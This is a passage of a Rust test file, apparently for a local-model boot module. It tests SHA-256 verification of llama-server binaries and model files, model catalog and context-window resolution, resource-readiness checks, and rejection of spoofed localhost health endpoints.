use super::{model_path_in, resolve_llama_server, sha256_file, verify_model_file};
use crate::boot::model::{build_server_args, MODEL_SHA256, MODEL_SIZE_BYTES};
use sha2::{Digest, Sha256};
use std::io::Write;
use std::path::PathBuf;

fn pack_test_llama_tar_gz(
    scratch_dir: &std::path::Path,
    archive_name: &'static str,
    payload: &[u8],
) -> (Vec<u8>, &'static str, u64) {
    use crate::safety::process_env::SanitizedEnvExt;

    let pkg_root = scratch_dir.join("pkg_src");
    let pkg_bin_dir = pkg_root.join("build").join("bin");
    std::fs::create_dir_all(&pkg_bin_dir).unwrap();
    let staged_bin = pkg_bin_dir.join(super::LLAMA_SERVER_BIN_NAME);
    std::fs::write(&staged_bin, payload).unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mut perms = std::fs::metadata(&staged_bin).unwrap().permissions();
        perms.set_mode(0o755);
        std::fs::set_permissions(&staged_bin, perms).unwrap();
    }
    let archive_out = scratch_dir.join(archive_name);
    let tar_bin = crate::engine::runtime_catalog::preferred_tar_executable();
    let status = std::process::Command::new(&tar_bin)
        .sanitized_env()
        .arg("-czf")
        .arg(&archive_out)
        .arg("-C")
        .arg(&pkg_root)
        .arg("build")
        .status()
        .expect("pack test llama-server tar.gz");
    assert!(status.success(), "tar -czf failed with {status}");
    let archive_bytes = std::fs::read(&archive_out).unwrap();
    let archive_sha = sha256_file(&archive_out).unwrap();
    let leaked_sha: &'static str = Box::leak(archive_sha.into_boxed_str());
    let size_bytes = archive_bytes.len() as u64;
    (archive_bytes, leaked_sha, size_bytes)
}

fn write_verified_test_llama_binary(
    dir: &std::path::Path,
    payload: &[u8],
) -> (PathBuf, super::LlamaServerRuntimeSpec) {
    std::fs::create_dir_all(dir).unwrap();
    let bin = dir.join(super::LLAMA_SERVER_BIN_NAME);
    std::fs::write(&bin, payload).unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mut perms = std::fs::metadata(&bin).unwrap().permissions();
        perms.set_mode(0o755);
        std::fs::set_permissions(&bin, perms).unwrap();
    }
    let scratch = tempfile::tempdir().unwrap();
    let archive_name = "test-llama-runtime.tar.gz";
    let (archive_bytes, archive_sha, size_bytes) =
        pack_test_llama_tar_gz(scratch.path(), archive_name, payload);
    std::fs::write(dir.join(archive_name), &archive_bytes).unwrap();
    let bin_sha = sha256_file(&bin).unwrap();
    std::fs::write(
        dir.join(super::LLAMA_RUNTIME_MARKER_FILE),
        format!("{archive_sha}\n"),
    )
    .unwrap();
    std::fs::write(
        dir.join(super::LLAMA_RUNTIME_BIN_MARKER_FILE),
        format!("{bin_sha}\n"),
    )
    .unwrap();
    let spec = super::LlamaServerRuntimeSpec {
        os: std::env::consts::OS,
        arch: std::env::consts::ARCH,
        archive_name,
        url: "http://127.0.0.1:9/test-llama-runtime.tar.gz",
        sha256: archive_sha,
        size_bytes,
    };
    (bin, spec)
}

#[test]
fn resolve_llama_server_prefers_env_over_path() {
    // Unverified or missing paths MUST NOT pass `resolve_llama_server` (`Slice 9 Issue 1 & Issue 9`).
    assert_eq!(
        resolve_llama_server(
            Some("/opt/llama/bin/llama-server".to_string()),
            Some(PathBuf::from("/usr/bin/llama-server")),
        ),
        None
    );

    let tmp = tempfile::tempdir().unwrap();
    let shared_payload = b"#!/bin/sh\necho archive-verified\n";
    let (verified_path, shared_spec) =
        write_verified_test_llama_binary(&tmp.path().join("path_bin"), shared_payload);
    let (verified_env, _) =
        write_verified_test_llama_binary(&tmp.path().join("env_bin"), shared_payload);
    // Copy the exact same archive into `env_bin` so both directories match `shared_spec`
    // (tar timestamps could otherwise differ by 1 second).
    std::fs::copy(
        tmp.path().join("path_bin").join(shared_spec.archive_name),
        tmp.path().join("env_bin").join(shared_spec.archive_name),
    )
    .unwrap();
    let unverified_dir = tmp.path().join("unverified");
    std::fs::create_dir_all(&unverified_dir).unwrap();
    let unverified_bin = unverified_dir.join(super::LLAMA_SERVER_BIN_NAME);
    std::fs::write(&unverified_bin, b"#!/bin/sh\necho unverified\n").unwrap();

    // Sidecar-only directory echoing a public catalog SHA-256 WITHOUT the pinned archive is rejected.
    let sidecar_only_dir = tmp.path().join("sidecar_only");
    std::fs::create_dir_all(&sidecar_only_dir).unwrap();
    let sidecar_only_bin = sidecar_only_dir.join(super::LLAMA_SERVER_BIN_NAME);
    std::fs::write(&sidecar_only_bin, shared_payload).unwrap();
    std::fs::write(
        sidecar_only_dir.join(super::LLAMA_RUNTIME_MARKER_FILE),
        format!("{}\n", super::LLAMA_SERVER_RUNTIMES[0].sha256),
    )
    .unwrap();
    std::fs::write(
        sidecar_only_dir.join(super::LLAMA_RUNTIME_BIN_MARKER_FILE),
        format!("{}\n", sha256_file(&sidecar_only_bin).unwrap()),
    )
    .unwrap();
    assert_eq!(
        resolve_llama_server(
            Some(sidecar_only_bin.display().to_string()),
            Some(sidecar_only_bin.clone()),
        ),
        None,
        "sidecars without pinned catalog archive must fail closed"
    );

    // Canonical order: archive-verified bundled/boot_dir/PATH wins over LLAMA_SERVER env override.
    assert_eq!(
        super::resolve_llama_server_with_spec(
            Some(verified_env.display().to_string()),
            Some(verified_path.clone()),
            Some(&shared_spec),
        ),
        Some(verified_path.clone())
    );
    assert_eq!(
        super::resolve_llama_server_with_spec(
            Some(unverified_bin.display().to_string()),
            Some(verified_path.clone()),
            Some(&shared_spec),
        ),
        Some(verified_path)
    );
    // Archive-verified LLAMA_SERVER override succeeds when bundled/boot_dir/PATH is absent or unverified.
    assert_eq!(
        super::resolve_llama_server_with_spec(
            Some(verified_env.display().to_string()),
            Some(unverified_bin.clone()),
            Some(&shared_spec),
        ),
        Some(verified_env)
    );
    assert_eq!(
        super::resolve_llama_server_with_spec(
            Some(unverified_bin.display().to_string()),
            None,
            Some(&shared_spec),
        ),
        None
    );

    // `check_llama_server` fails closed when only an unverified or missing `LLAMA_SERVER` is set.
    let empty_boot = tmp.path().join("empty_boot");
    std::fs::create_dir_all(&empty_boot).unwrap();
    let _env_guard =
        crate::test_support::EnvGuard::capture(&["LLAMA_SERVER", "PATH", "SELFWARE_BOOT_DIR"]);
    std::env::set_var("SELFWARE_BOOT_DIR", &empty_boot);
    std::env::set_var("PATH", "");
    std::env::set_var("LLAMA_SERVER", &unverified_bin);
    let chk_unverified = crate::boot::check::check_llama_server();
    assert_eq!(
        chk_unverified.status,
        crate::boot::check::BootCheckStatus::Fail
    );
    std::env::set_var("LLAMA_SERVER", tmp.path().join("missing-llama-server"));
    let chk_missing = crate::boot::check::check_llama_server();
    assert_eq!(
        chk_missing.status,
        crate::boot::check::BootCheckStatus::Fail
    );
}

#[test]
fn resolve_llama_server_falls_back_to_path_lookup() {
    let tmp = tempfile::tempdir().unwrap();
    let (verified, spec) =
        write_verified_test_llama_binary(&tmp.path().join("bin"), b"#!/bin/sh\necho verified\n");
    assert_eq!(
        super::resolve_llama_server_with_spec(None, Some(verified.clone()), Some(&spec)),
        Some(verified.clone())
    );
    // Empty env var is treated as unset.
    assert_eq!(
        super::resolve_llama_server_with_spec(
            Some(String::new()),
            Some(verified.clone()),
            Some(&spec)
        ),
        Some(verified)
    );
    // Unverified path candidate fails closed.
    assert_eq!(
        super::resolve_llama_server_with_spec(
            None,
            Some(PathBuf::from("/usr/bin/llama-server")),
            Some(&spec)
        ),
        None
    );
}

#[test]
fn resolve_llama_server_none_when_nothing_found() {
    assert_eq!(resolve_llama_server(None, None), None);
}

#[test]
fn sha256_file_matches_known_digest() {
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("blob");
    std::fs::write(&file, b"hello boot").unwrap();
    let expected = format!("{:x}", Sha256::digest(b"hello boot"));
    assert_eq!(sha256_file(&file).unwrap(), expected);
}

#[test]
fn verify_model_file_rejects_wrong_size_and_digest() {
    let dir = tempfile::tempdir().unwrap();
    let file = model_path_in(dir.path());
    std::fs::write(&file, b"not the model").unwrap();
    assert!(!verify_model_file(&file).unwrap());
}

/// A file with the right SIZE but wrong content must still fail on the
/// digest (the size gate is a fast path, not the check).
#[test]
fn verify_model_file_size_alone_is_not_enough() {
    let dir = tempfile::tempdir().unwrap();
    let file = model_path_in(dir.path());
    let mut f = std::fs::File::create(&file).unwrap();
    // Sparse write: one byte at the end gives the exact size cheaply.
    f.write_all(&[0u8]).unwrap();
    f.set_len(MODEL_SIZE_BYTES).unwrap();
    drop(f);
    assert_eq!(std::fs::metadata(&file).unwrap().len(), MODEL_SIZE_BYTES);
    assert!(!verify_model_file(&file).unwrap());
    // And its digest is definitely not the pinned one.
    assert_ne!(sha256_file(&file).unwrap(), MODEL_SHA256);
}

#[test]
fn build_server_args_cpu_safe_and_aliased() {
    let args = build_server_args(PathBuf::from("/tmp/m.gguf").as_path(), 8787);
    let joined = args.join(" ");
    assert!(joined.contains("-m /tmp/m.gguf"));
    assert!(joined.contains("--port 8787"));
    assert!(joined.contains("--host 127.0.0.1"));
    assert!(joined.contains("--alias boot-assistant"));
    assert!(joined.contains("-c 8192"));
    // No GPU assumption in the recovery path.
    assert!(!args.iter().any(|a| a == "-ngl"));
}

#[test]
fn bundled_llama_server_and_model_candidates_prioritize_exe_dir() {
    use super::{
        bundled_llama_server_candidates, bundled_model_candidates, find_llama_server_in_path,
        is_boot_server_endpoint, MODEL_FILE_NAME,
    };

    let exe_dir = PathBuf::from("/opt/selfware-dist");
    let boot = PathBuf::from("/home/user/.local/share/selfware/boot");
    let server_candidates = bundled_llama_server_candidates(Some(&exe_dir), &boot);
    assert!(server_candidates[0].starts_with(&exe_dir));
    assert!(server_candidates.iter().any(|p| p.starts_with(&boot)));

    let model_candidates = bundled_model_candidates(Some(&exe_dir), Some(" /custom/model.gguf "));
    assert_eq!(model_candidates[0], PathBuf::from("/custom/model.gguf"));
    assert_eq!(
        model_candidates[1],
        exe_dir.join("models").join(MODEL_FILE_NAME)
    );
    assert_eq!(model_candidates[2], exe_dir.join(MODEL_FILE_NAME));

    let temp = tempfile::tempdir().unwrap();
    let bin_name = if cfg!(windows) {
        "llama-server.exe"
    } else {
        "llama-server"
    };
    let fake_bin = temp.path().join(bin_name);
    std::fs::write(&fake_bin, b"#!/bin/sh\n").unwrap();
    assert_eq!(
        find_llama_server_in_path(Some(temp.path().as_os_str())),
        Some(fake_bin)
    );

    assert!(is_boot_server_endpoint("http://127.0.0.1:8787/v1"));
    assert!(is_boot_server_endpoint("http://localhost:8787/v1/"));
    assert!(is_boot_server_endpoint("http://127.0.0.1:8788/v1"));
    assert!(is_boot_server_endpoint("http://127.0.0.1:8797/v1"));
    assert!(!is_boot_server_endpoint("http://127.0.0.1:8798/v1"));
    assert!(!is_boot_server_endpoint("https://llm.selfware.design/v1"));

    assert!(super::is_llama_health_json(r#"{"status":"ok"}"#));
    assert!(!super::is_llama_health_json(
        r#"{"status":"ok","is_stub":true,"neural_inference":false}"#
    ));
    assert!(!super::is_llama_health_json(
        r#"{"status":"ok","neural_inference":false}"#
    ));
    assert!(super::is_stub_health_json(
        r#"{"status":"ok","is_stub":true,"neural_inference":false}"#
    ));
    assert!(!super::is_stub_health_json(r#"{"status":"ok"}"#));
    assert!(!super::is_llama_health_json(
        "<!doctype html><html><body>SPA</body></html>"
    ));
    assert!(!super::is_llama_health_json(r#"{"status":"loading"}"#));

    let mem = super::measure_memory_snapshot();
    assert!(mem.selfware_rss_mb > 0, "selfware_rss_mb must be measured");
    assert!(mem.system_total_mb > 0, "system_total_mb must be measured");
    assert!(mem.summary_line().contains("MiB RSS"));

    let lfm3_1gb = super::find_boot_model_spec("lfm3-1.7b-gsq-1gb").expect("1GB LFM3 spec");
    assert_eq!(lfm3_1gb.file_name, "LFM3-1.7B-GSQ-1GB-IQ4_XS_RCO.gguf");
    assert_eq!(lfm3_1gb.size_bytes, 999_984_736);
    assert!(lfm3_1gb.url.contains("kaitchup/LFM3-1.7B-GSQ-GGUF"));
    assert_eq!(super::shipped_boot_model_spec().id, "boot-assistant");
    assert_eq!(
        super::shipped_boot_model_spec().file_name,
        "functiongemma-270m-it-UD-Q6_K_XL.gguf"
    );
    assert_eq!(super::SHIPPED_BOOT_MODEL_ID, "boot-assistant");
    assert_eq!(super::PRIMARY_LOCAL_CODING_MODEL_ID, "lfm3-1.7b-gsq-1gb");

    let fg = super::find_boot_model_spec("functiongemma-270m-it").expect("FunctionGemma 270M spec");
    assert_eq!(fg.id, "boot-assistant");
    assert_eq!(fg.file_name, "functiongemma-270m-it-UD-Q6_K_XL.gguf");
    assert_eq!(fg.size_bytes, 286_162_144);
    assert!(fg.url.contains("unsloth/functiongemma-270m-it-GGUF"));
    assert_eq!(
        super::resolve_boot_model_context(Some("functiongemma-270m-it"), None),
        32_768
    );

    let ready_high = super::evaluate_model_resource_readiness(lfm3_1gb, 65_536, true, 4096, 8192);
    assert!(ready_high.is_ready());
    assert_eq!(ready_high.recommended_model_id, "lfm3-1.7b-gsq-256k");
    assert!(!ready_high.tips.is_empty());

    let low_ram = super::evaluate_model_resource_readiness(lfm3_1gb, 131_072, false, 800, 2048);
    assert!(!low_ram.ram_ok);
    assert!(low_ram.disk_ok);
    assert_eq!(low_ram.recommended_model_id, "boot-assistant");
    assert!(low_ram
        .tips
        .iter()
        .any(|t| t.contains("functiongemma-270m-it")));

    let low_disk = super::evaluate_model_resource_readiness(lfm3_1gb, 65_536, false, 4096, 500);
    assert!(low_disk.ram_ok);
    assert!(!low_disk.disk_ok);
    assert!(low_disk
        .tips
        .iter()
        .any(|t| t.contains("Disk space low") && t.contains("SELFWARE_BOOT_MODEL")));

    let banner = super::format_download_preflight_banner(
        fg,
        PathBuf::from("/tmp/functiongemma-270m-it-UD-Q6_K_XL.gguf").as_path(),
        &ready_high,
    );
    assert!(banner.contains("Selfware Local Model Download"));
    assert!(banner.contains("functiongemma-270m-it-UD-Q6_K_XL.gguf"));
    assert!(banner.contains("Host RAM:"));
    assert!(banner.contains("Host Disk:"));

    let bar_half = super::format_download_progress_bar(143_081_072, 286_162_144, 5.0);
    assert!(bar_half.contains("50.0%"));
    assert!(bar_half.contains("MiB/s"));
    assert!(bar_half.contains("ETA"));
    let bar_done = super::format_download_progress_bar(286_162_144, 286_162_144, 8.0);
    assert!(bar_done.contains("100.0%"));
    assert!(bar_done.contains("done"));

    let lfm3_slq = super::find_boot_model_spec("lfm3-1.7b-gsq-slq").expect("SLQ LFM3 spec");
    assert_eq!(lfm3_slq.file_name, "LFM3-1.7B-GSQ-Q6_K_SLQ.gguf");
    assert_eq!(lfm3_slq.size_bytes, 1_587_721_664);
    assert!(lfm3_slq.url.contains("kaitchup/LFM3-1.7B-GSQ-GGUF"));

    assert_eq!(super::pick_boot_model_for_memory(1024).id, "boot-assistant");
    assert_eq!(
        super::pick_boot_model_for_memory(2048).id,
        "lfm3-1.7b-gsq-1gb"
    );
    assert_eq!(
        super::pick_boot_model_for_memory(4096).id,
        "lfm3-1.7b-gsq-slq"
    );
    assert_eq!(
        super::pick_boot_model_for_memory(8192).id,
        "ternary-bonsai-2.5-27b-ptq1"
    );
    assert_eq!(
        super::pick_boot_model_for_memory(16_384).id,
        "inkling-2-mini-gsq-rco-q2k-xl"
    );

    let bonsai =
        super::find_boot_model_spec("ternary-bonsai-2.5-27b-ptq1").expect("Bonsai 27B spec");
    assert_eq!(bonsai.file_name, "Ternary-Bonsai-2.5-27B-PTQ1_0.gguf");
    assert_eq!(bonsai.size_bytes, 5_993_834_848);
    assert_eq!(
        super::resolve_boot_model_context(Some("bonsai-27b"), None),
        32_768
    );

    let inkling =
        super::find_boot_model_spec("inkling-2-mini-gsq-rco-q2k-xl").expect("Inkling 2 Mini spec");
    assert_eq!(inkling.file_name, "Inkling-2-Mini-GSQ-RCO-Q2_K_XL.gguf");
    assert_eq!(inkling.size_bytes, 9_792_516_224);
    assert_eq!(
        super::resolve_boot_model_context(Some("inkling-2-mini"), None),
        32_768
    );
}

#[test]
fn lfm3_context_windows_64k_128k_256k_and_platform_runtimes_resolve() {
    use super::{
        build_server_args_with_context, find_boot_model_spec, llama_runtime_spec_for,
        resolve_boot_model_context, runtime_marker_matches, LFM3_CTX_128K, LFM3_CTX_256K,
        LFM3_CTX_64K, LFM3_SUPPORTED_CONTEXTS, LLAMA_RUNTIME_MARKER_FILE,
    };

    assert_eq!(LFM3_SUPPORTED_CONTEXTS, &[65_536, 131_072, 262_144]);

    // Every target platform (macOS arm64/x64, Linux x64/arm64, Windows x64/arm64)
    // has an exact pinned b12859 runtime archive, SHA-256 digest, and byte size.
    for (os, arch, expected_archive, expected_sha256, expected_size) in [
        (
            "macos",
            "aarch64",
            "llama-b12859-bin-macos-arm64.tar.gz",
            "9b707737264d11dc6dac579734dc69549a893783a478f0e18f799dc79a4be6c4",
            16_968_100u64,
        ),
        (
            "macos",
            "x86_64",
            "llama-b12859-bin-macos-x64.tar.gz",
            "57a4c7863db018f51340f5e23ec59dfc47c9faf36ba096eae7c6208d272e6799",
            12_700_544u64,
        ),
        (
            "linux",
            "x86_64",
            "llama-b12859-bin-ubuntu-x64.tar.gz",
            "a004673e64cf0a3233051fecad49189ae41d4448f47d80058aed58a675e63e84",
            23_597_407u64,
        ),
        (
            "linux",
            "aarch64",
            "llama-b12859-bin-ubuntu-arm64.tar.gz",
            "648f6f3b93323196db82eacd9739a323e85663f97fb5989d004589da1003477a",
            19_137_544u64,
        ),
        (
            "windows",
            "x86_64",
            "llama-b12859-bin-win-cpu-x64.zip",
            "d62318c961794b46b690470490a856397d242f65d1a9122ace0a1dcbc82b8cc4",
            25_420_861u64,
        ),
        (
            "windows",
            "aarch64",
            "llama-b12859-bin-win-cpu-arm64.zip",
            "764db5f7d44f7a3e65f499cee8b0b81f519c274ea87da2fc18ef28c78bce8bc9",
            13_445_418u64,
        ),
    ] {
        let spec = llama_runtime_spec_for(os, arch)
            .unwrap_or_else(|| panic!("missing runtime spec for {os}/{arch}"));
        assert_eq!(spec.archive_name, expected_archive);
        assert_eq!(spec.sha256, expected_sha256);
        assert_eq!(spec.size_bytes, expected_size);
        assert!(spec.url.contains("/b12859/"));
    }

    // .runtime-sha256 marker rejects missing or stale (e.g. b12110) caches and accepts b12859
    let rt_dir = tempfile::tempdir().unwrap();
    let bin_dir = rt_dir.path().join("bin");
    std::fs::create_dir_all(&bin_dir).unwrap();
    let macos_spec = llama_runtime_spec_for("macos", "aarch64").unwrap();
    assert!(!runtime_marker_matches(&bin_dir, macos_spec.sha256));
    std::fs::write(
        bin_dir.join(LLAMA_RUNTIME_MARKER_FILE),
        "000000000000000000000000000000000000000000000000000000000000b121\n",
    )
    .unwrap();
    assert!(!runtime_marker_matches(&bin_dir, macos_spec.sha256));
    std::fs::write(
        bin_dir.join(LLAMA_RUNTIME_MARKER_FILE),
        format!("{}\n", macos_spec.sha256),
    )
    .unwrap();
    assert!(runtime_marker_matches(&bin_dir, macos_spec.sha256));

    // Context-tagged aliases map to the 1GB LFM3 spec and their respective 64k/128k/256k windows
    for (alias, expected_ctx) in [
        ("lfm3-1.7b-gsq-64k", LFM3_CTX_64K),
        ("lfm3-1.7b-gsq-128k", LFM3_CTX_128K),
        ("lfm3-1.7b-gsq-256k", LFM3_CTX_256K),
        ("lfm3-1.7b-gsq-1gb", LFM3_CTX_64K),
    ] {
        let spec = find_boot_model_spec(alias).expect(alias);
        assert_eq!(spec.id, "lfm3-1.7b-gsq-1gb");
        assert_eq!(resolve_boot_model_context(Some(alias), None), expected_ctx);
    }

    // Explicit config context_length overrides default for lfm3-1.7b-gsq-1gb / slq
    assert_eq!(
        resolve_boot_model_context(Some("lfm3-1.7b-gsq-1gb"), Some(LFM3_CTX_128K)),
        LFM3_CTX_128K
    );
    assert_eq!(
        resolve_boot_model_context(Some("lfm3-1.7b-gsq-slq"), Some(LFM3_CTX_256K)),
        LFM3_CTX_256K
    );
    // Smaller explicit context_length overrides MUST be honored even on context-tagged aliases
    assert_eq!(
        resolve_boot_model_context(Some("lfm3-1.7b-gsq-256k"), Some(32_768)),
        32_768
    );
    assert_eq!(
        resolve_boot_model_context(Some("lfm3-1.7b-gsq-128k"), Some(16_384)),
        16_384
    );
    assert_eq!(
        resolve_boot_model_context(Some("lfm3-1.7b-gsq-256k"), Some(8_192)),
        8_192
    );
    assert_eq!(
        resolve_boot_model_context(Some("lfm3-1.7b-gsq-256k"), None),
        LFM3_CTX_256K
    );
    assert_eq!(
        resolve_boot_model_context(Some("lfm3-1.7b-gsq-256k"), Some(0)),
        LFM3_CTX_256K
    );

    // Server args for 64k and 128k use q8_0 KV cache + -np 1 --no-repack; 256k uses q4_0 KV cache (<2 GiB RSS)
    let model_path = PathBuf::from("/tmp/LFM3-1.7B-GSQ-1GB-IQ4_XS_RCO.gguf");
    let args_64k =
        build_server_args_with_context(&model_path, "lfm3-1.7b-gsq-64k", 8787, LFM3_CTX_64K);
    let joined_64k = args_64k.join(" ");
    assert!(joined_64k.contains("-c 65536"));
    assert!(joined_64k.contains("-np 1 --no-repack -fa on"));
    assert!(joined_64k.contains("-ctk q8_0 -ctv q8_0"));

    let args_128k =
        build_server_args_with_context(&model_path, "lfm3-1.7b-gsq-128k", 8787, LFM3_CTX_128K);
    let joined_128k = args_128k.join(" ");
    assert!(joined_128k.contains("-c 131072"));
    assert!(joined_128k.contains("-ctk q8_0 -ctv q8_0"));

    let args_256k =
        build_server_args_with_context(&model_path, "lfm3-1.7b-gsq-256k", 8787, LFM3_CTX_256K);
    let joined_256k = args_256k.join(" ");
    assert!(joined_256k.contains("-c 262144"));
    assert!(joined_256k.contains("-np 1 --no-repack -fa on"));
    assert!(joined_256k.contains("-ctk q4_0 -ctv q4_0"));
}

#[test]
fn unmeasured_ram_and_disk_are_distinguished_from_fits() {
    let fg = super::shipped_boot_model_spec();
    // Disk 0 (unknown / unmounted) must NOT claim FITS when model is not yet cached.
    let unmeasured_disk = super::evaluate_model_resource_readiness(fg, 32_768, false, 4096, 0);
    assert!(unmeasured_disk.ram_ok);
    assert!(!unmeasured_disk.disk_measured);
    assert!(!unmeasured_disk.disk_ok);
    assert!(!unmeasured_disk.is_ready());
    assert!(unmeasured_disk
        .tips
        .iter()
        .any(|t| t.contains("unmeasured")));

    // Unmeasured RAM must NOT claim FITS either.
    let unmeasured_ram = super::evaluate_model_resource_readiness_with_measurement(
        fg, 32_768, false, 0, false, 4096, true,
    );
    assert!(!unmeasured_ram.ram_measured);
    assert!(!unmeasured_ram.ram_ok);
    assert!(!unmeasured_ram.is_ready());

    // Cached file (`model_already_downloaded == true`) with unmeasured disk MUST STILL
    // set `disk_ok == false` and `is_ready() == false` (64 MiB runtime scratch floor unverified).
    let cached_unmeasured_disk = super::evaluate_model_resource_readiness_with_measurement(
        fg, 32_768, true, 4096, true, 0, false,
    );
    assert!(cached_unmeasured_disk.ram_ok);
    assert!(!cached_unmeasured_disk.disk_measured);
    assert!(!cached_unmeasured_disk.disk_ok);
    assert!(!cached_unmeasured_disk.is_ready());
    assert!(cached_unmeasured_disk
        .summary_line()
        .contains("[UNMEASURED]"));
    assert!(cached_unmeasured_disk
        .tips
        .iter()
        .any(|t| t.contains("unmeasured")));

    // Cached file with measured disk below the 64 MiB scratch floor fails `disk_ok` & `is_ready()`.
    let cached_low_scratch = super::evaluate_model_resource_readiness_with_measurement(
        fg, 32_768, true, 4096, true, 32, true,
    );
    assert!(cached_low_scratch.disk_measured);
    assert!(!cached_low_scratch.disk_ok);
    assert!(!cached_low_scratch.is_ready());

    // Cached file with measured disk >= 64 MiB scratch floor passes `disk_ok` & `is_ready()`.
    let cached_ok = super::evaluate_model_resource_readiness_with_measurement(
        fg, 32_768, true, 4096, true, 64, true,
    );
    assert!(cached_ok.disk_measured);
    assert!(cached_ok.disk_ok);
    assert!(cached_ok.is_ready());
}

#[test]
fn check_download_progress_rejects_oversized_stream() {
    use super::{check_download_complete, check_download_progress};

    let exact = check_download_progress(MODEL_SIZE_BYTES - 16, 16, MODEL_SIZE_BYTES).unwrap();
    assert_eq!(exact, MODEL_SIZE_BYTES);
    check_download_complete(exact, MODEL_SIZE_BYTES).unwrap();

    let err = check_download_progress(MODEL_SIZE_BYTES, 1, MODEL_SIZE_BYTES)
        .expect_err("stream exceeding MODEL_SIZE_BYTES must fail immediately");
    assert!(err.to_string().contains("exceeded expected size"));

    let truncated = check_download_complete(MODEL_SIZE_BYTES - 1, MODEL_SIZE_BYTES)
        .expect_err("truncated stream must fail before atomic replace");
    assert!(truncated.to_string().contains("truncated"));
}

#[cfg(unix)]
#[test]
fn verify_model_file_rejects_symlink() {
    let dir = tempfile::tempdir().unwrap();
    let target = dir.path().join("target.gguf");
    std::fs::write(&target, b"placeholder").unwrap();
    let link = model_path_in(dir.path());
    std::os::unix::fs::symlink(&target, &link).unwrap();
    assert!(!verify_model_file(&link).unwrap());
}

#[tokio::test]
async fn non_llama_html_server_is_rejected_by_is_boot_server_healthy() {
    use std::io::Read;
    use std::net::TcpListener;

    // 1. Spawn a mock local web server (e.g. a dev SPA on localhost) returning 200 OK text/html
    let html_listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let html_port = html_listener.local_addr().unwrap().port();
    std::thread::spawn(move || {
        if let Ok((mut stream, _)) = html_listener.accept() {
            let mut buf = [0u8; 512];
            let _ = stream.read(&mut buf);
            let body = "<!doctype html><html><body>not llama-server</body></html>";
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            let _ = stream.write_all(resp.as_bytes());
        }
    });
    assert!(
        !super::is_boot_server_healthy(html_port).await,
        "HTML SPA returning 200 OK must not be mistaken for a healthy llama-server"
    );

    // 2. Spawn a generic foreign HTTP service returning bare `{"status":"ok"}` on `/health`
    // and 404 on `/v1/models` — must NOT be mistaken for a loaded boot server.
    let foreign_listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let foreign_port = foreign_listener.local_addr().unwrap().port();
    std::thread::spawn(move || {
        for _ in 0..2 {
            if let Ok((mut stream, _)) = foreign_listener.accept() {
                let mut buf = [0u8; 512];
                let n = stream.read(&mut buf).unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let resp = if req.starts_with("GET /v1/models") {
                    "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                        .to_string()
                } else {
                    let body = r#"{"status":"ok"}"#;
                    format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        body.len(),
                        body
                    )
                };
                let _ = stream.write_all(resp.as_bytes());
            }
        }
    });
    assert!(
        !super::is_boot_server_healthy(foreign_port).await,
        "Foreign HTTP service returning bare status:ok without a loaded model must be rejected"
    );

    // 3. Spawn a server whose `/health` has `slots_idle` but `/v1/models` advertises `is_stub: true`
    // — must still be rejected.
    let spoofed_stub_listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let spoofed_stub_port = spoofed_stub_listener.local_addr().unwrap().port();
    std::thread::spawn(move || {
        for _ in 0..2 {
            if let Ok((mut stream, _)) = spoofed_stub_listener.accept() {
                let mut buf = [0u8; 512];
                let n = stream.read(&mut buf).unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let body = if req.starts_with("GET /v1/models") {
                    r#"{"object":"list","is_stub":true,"data":[{"id":"boot-assistant","is_stub":true}]}"#
                } else {
                    r#"{"status":"ok","slots_idle":1}"#
                };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                    body.len(),
                    body
                );
                let _ = stream.write_all(resp.as_bytes());
            }
        }
    });
    assert!(
        !super::is_boot_server_healthy(spoofed_stub_port).await,
        "Stub /v1/models must be rejected even if /health included slots_idle"
    );

    // 4. Spawn a generic service returning bare `{"status":"ok"}` on `/health` AND a
    // flag-less `/v1/models` catalog (no llama slots, no `owned_by: llamacpp`, no
    // `meta`, no native engine proof) — MUST be rejected.
    let generic_catalog_listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let generic_catalog_port = generic_catalog_listener.local_addr().unwrap().port();
    std::thread::spawn(move || {
        for _ in 0..2 {
            if let Ok((mut stream, _)) = generic_catalog_listener.accept() {
                let mut buf = [0u8; 512];
                let n = stream.read(&mut buf).unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let body = if req.starts_with("GET /v1/models") {
                    r#"{"object":"list","data":[{"id":"boot-assistant"}]}"#
                } else {
                    r#"{"status":"ok"}"#
                };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                    body.len(),
                    body
                );
                let _ = stream.write_all(resp.as_bytes());
            }
        }
    });
    assert!(
        !super::is_boot_server_healthy(generic_catalog_port).await,
        "Generic status:ok plus flag-less /v1/models catalog must be rejected"
    );

    // 5. Spawn a server with `slots_idle: 0` (even if `model` is set on `/health`) and 404,
    // non-JSON, or empty `data` on `/v1/models` — MUST be rejected.
    for health_payload in [
        r#"{"status":"ok","slots_idle":0}"#,
        r#"{"status":"ok","slots_idle":0,"model":"boot-assistant"}"#,
    ] {
        for bad_models_resp in [
            "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
            "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 10\r\nConnection: close\r\n\r\nnot-a-json",
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 27\r\nConnection: close\r\n\r\n{\"object\":\"list\",\"data\":[]}",
        ] {
            let slots_only_listener = TcpListener::bind("127.0.0.1:0").unwrap();
            let slots_only_port = slots_only_listener.local_addr().unwrap().port();
            let models_reply = bad_models_resp.to_string();
